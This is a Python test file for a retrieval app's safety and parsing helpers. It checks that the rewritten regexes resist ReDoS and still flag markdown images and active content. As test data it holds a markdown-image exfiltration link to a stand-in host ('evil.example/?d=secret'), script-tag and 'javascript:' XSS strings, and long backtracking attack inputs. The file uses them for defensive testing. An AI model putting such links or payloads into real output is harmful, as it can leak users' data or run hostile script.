"""Linear-time guards for regexes that see model output, user questions or document text (CodeQL py/polynomial-redos).

Each attack string is 50 000 characters; the old patterns took 0,6 s to 18 s on them, the new code under 10 ms. Every check keeps
detecting what it detected before: the cases below are the ones the old regexes matched.
"""

from __future__ import annotations

import itertools
import random
import re
import time
from collections.abc import Callable, Sequence
from typing import Any

import pytest

from app.rag import multidoc
from app.rag.reasoning import plan_retrieval
from app.rag.safety import _has_markdown_image, defang_tag, has_active_content
from app.rag.text import outer_braces

ATTACK_CHARS = 50_000
LIMIT_SECONDS = 0.5


def _elapsed(fn: Callable[[str], Any], text: str) -> float:
    start = time.perf_counter()
    fn(text)
    return time.perf_counter() - start


def _attack(seed: str, tail: str = "") -> str:
    return (seed * (ATTACK_CHARS // len(seed) + 1))[: ATTACK_CHARS - len(tail)] + tail


@pytest.mark.parametrize(
    "text",
    [
        _attack("!["),
        _attack("!["," ]"),
        _attack("![]("),
        _attack("![x]["),
        _attack("![a]x"),
        "![" + "a" * (ATTACK_CHARS - 2),
    ],
)
def test_markdown_image_check_is_linear(text: str) -> None:
    assert _elapsed(has_active_content, text) < LIMIT_SECONDS


@pytest.mark.parametrize(
    "text",
    [
        "See ![exfil](https://evil.example/?d=secret) for details.",
        "![exfil][ref]",
        "![](x)",
        "![a\nb](\nc)",
        "![a(b](c)",
        "![![a](b)",
        "x ![ ] ![a](b)",
        "![a](()",
        "![a]([b)c",
    ],
)
def test_markdown_images_are_still_detected(text: str) -> None:
    assert has_active_content(text)


@pytest.mark.parametrize(
    "text",
    ["![a]((", "![a] (b)", "![a](b", "![a][b", "!a](b)", "[a](b)", "![a", "El contrato vence el 2026-12-31 [1].", "![a]x![b"],
)
def test_text_without_markdown_images_stays_clean(text: str) -> None:
    assert not has_active_content(text)


def test_other_active_content_is_still_detected_next_to_brackets() -> None:
    assert has_active_content("![a <script>alert(1)</script>")
    assert has_active_content("![" * 10 + "java\u200bscript:alert(1)")


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ('{"a": 1}', '{"a": 1}'),
        ('pre {"a": {"b": 2}} post } tail', '{"a": {"b": 2}} post }'),
        ("{\n}", "{\n}"),
        ("} {", None),
        ("no braces", None),
        ("{{{", None),
    ],
)
def test_outer_braces_matches_the_old_regex_span(text: str, expected: str | None) -> None:
    assert outer_braces(text) == expected


def test_outer_braces_is_linear() -> None:
    assert _elapsed(outer_braces, _attack("{")) < LIMIT_SECONDS
    assert _elapsed(outer_braces, _attack("{", "}")) < LIMIT_SECONDS


class _PlannerLLM:
    name = "gemini"

    def __init__(self, raw: str) -> None:
        self.raw = raw

    def complete(self, system: str, prompt: str) -> str:
        return self.raw


def test_planner_survives_a_model_output_of_open_braces() -> None:
    start = time.perf_counter()
    plan = plan_retrieval("plazo de pago", _PlannerLLM(_attack("{")))
    assert time.perf_counter() - start < LIMIT_SECONDS
    assert plan.queries == ("plazo de pago",)


def test_planner_still_reads_json_wrapped_in_prose() -> None:
    raw = 'Aquí va: {"standalone": "plazo de pago del contrato", "queries": ["plazo de pago"]} listo.'
    plan = plan_retrieval("¿y el plazo?", _PlannerLLM(raw))
    assert plan.queries == ("plazo de pago",)
    assert plan.standalone == "plazo de pago del contrato"


@pytest.mark.parametrize(
    "text",
    [
        "1 enero" + " " * (ATTACK_CHARS - 8) + "x",
        "1 enero de" + " " * (ATTACK_CHARS - 11) + "x",
        _attack("by "),
        _attack("dentro de "),
        _attack("1/1/"),
        _attack("within x (1"),
    ],
)
def test_deadline_regex_is_linear(text: str) -> None:
    assert _elapsed(multidoc.deadline_in, text) < LIMIT_SECONDS


@pytest.mark.parametrize(
    ("sentence", "deadline"),
    [
        ("Pagará a más tardar el 30 de junio de 2027.", "a más tardar el 30 de junio de 2027"),
        ("Pagará a más tardar el 30 de junio del  2027.", "a más tardar el 30 de junio del  2027"),
        ("Pagará el 30 junio 2027 sin falta.", "30 junio 2027"),
        ("Pagará el 30 de junio de2027.", "30 de junio de2027"),
        ("Pagará el 30 de junio  de  2027.", "30 de junio  de  2027"),
        ("Pagará el 30 de junio de este año.", "30 de junio"),
        ("Pagará el 30 de junio" + " " * 40 + "x.", "30 de junio"),
    ],
)
def test_deadline_regex_keeps_its_matches(sentence: str, deadline: str) -> None:
    assert multidoc.deadline_in(sentence) == deadline


@pytest.mark.parametrize(
    ("fn", "text"),
    [
        (multidoc.responsible_in, _attack("A de ")),
        (multidoc.responsible_in, _attack("a cargo de el ")),
        (multidoc.is_obligation, _attack("ha de a")),
        (multidoc.is_obligation, _attack("Aa")),
    ],
)
def test_other_multidoc_regexes_are_linear(fn: Callable[[str], Any], text: str) -> None:
    assert _elapsed(fn, text) < LIMIT_SECONDS


# ------------------------------------------------------------------ defang_tag (whole documents pass through it)
def test_defang_tag_is_linear() -> None:
    assert _elapsed(lambda t: defang_tag(t, "document"), "<" + " " * (ATTACK_CHARS - 2) + "x") < LIMIT_SECONDS
    assert _elapsed(lambda t: defang_tag(t, "passage"), _attack("< \t")) < LIMIT_SECONDS
    assert _elapsed(lambda t: defang_tag(t, "passage"), _attack("< / ")) < LIMIT_SECONDS


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("<document>", "<\u200bdocument>"),
        ("</document>", "</\u200bdocument>"),
        ("text </ DOCUMENT > and <  document>", "text </\u200bdocument > and <\u200bdocument>"),
        ("< \n / \t document x", "</\u200bdocument x"),
        ("<documents>", "<documents>"),
        ("<//document>", "<//document>"),
    ],
)
def test_defang_tag_keeps_its_replacements(text: str, expected: str) -> None:
    assert defang_tag(text, "document") == expected


# ------------------------------------------------------------------ differential checks against the old regexes
_OLD_IMAGE = re.compile(r"!\[[^\]]*\]\([^)]*\)|!\[[^\]]*\]\[[^\]]*\]")
_OLD_JSON = re.compile(r"\{.*\}", re.DOTALL)
_OLD_DEFANG = re.compile(r"<\s*(/?)\s*document\b", re.IGNORECASE)
_NEW_DATE_TAIL = r"(?:\s+(?:(?:de|del)\s*)?\d{4})?"
_OLD_DEADLINE = re.compile(
    multidoc._DEADLINE.pattern.replace(_NEW_DATE_TAIL, r"(?:\s+(?:de|del)?\s*\d{4})?"), re.IGNORECASE
)


def _random_texts(alphabet: Sequence[str], count: int = 4000, longest: int = 14) -> list[str]:
    """Synthetic strings made of ``alphabet``'s pieces (characters or whole words)."""
    rng = random.Random(20261225)  # fixed seed: the same synthetic strings on every run
    return ["".join(rng.choice(alphabet) for _ in range(rng.randint(0, longest))) for _ in range(count)]


def test_markdown_image_check_agrees_with_the_old_regex() -> None:
    for text in _random_texts(("![", "!", "[", "]", "(", ")", "a", " ", "\n"), count=20_000):
        assert _has_markdown_image(text) == bool(_OLD_IMAGE.search(text)), repr(text)


def test_outer_braces_agrees_with_the_old_regex() -> None:
    for text in _random_texts("{} a\n"):
        old = _OLD_JSON.search(text)
        assert outer_braces(text) == (old.group(0) if old else None), repr(text)


def test_defang_tag_agrees_with_the_old_regex() -> None:
    for text in _random_texts(("<", " ", "/", "\t", "document", "DOCUMENT", "documents", "x"), longest=10):
        old = _OLD_DEFANG.sub(lambda m: f"<{m.group(1)}\u200bdocument", text)
        assert defang_tag(text, "document") == old, repr(text)


def test_deadline_rewrite_matches_the_same_spans() -> None:
    assert _OLD_DEADLINE.pattern != multidoc._DEADLINE.pattern  # the old tail really was swapped back in
    texts = [
        f"Pagará el 30{s1}{de}junio{s2}{conn}{s3}{year}."
        for s1, de, s2, conn, s3, year in itertools.product(
            (" ", "  ", "\n"), ("", "de ", "de  "), ("", " ", "  ", "\n"), ("", "de", "del", "dex"), ("", " ", "  "),
            ("2027", "202", "x"),
        )
    ]
    for text in texts:
        old = _OLD_DEADLINE.search(text)
        new = multidoc._DEADLINE.search(text)
        assert (old.span() if old else None) == (new.span() if new else None), repr(text)
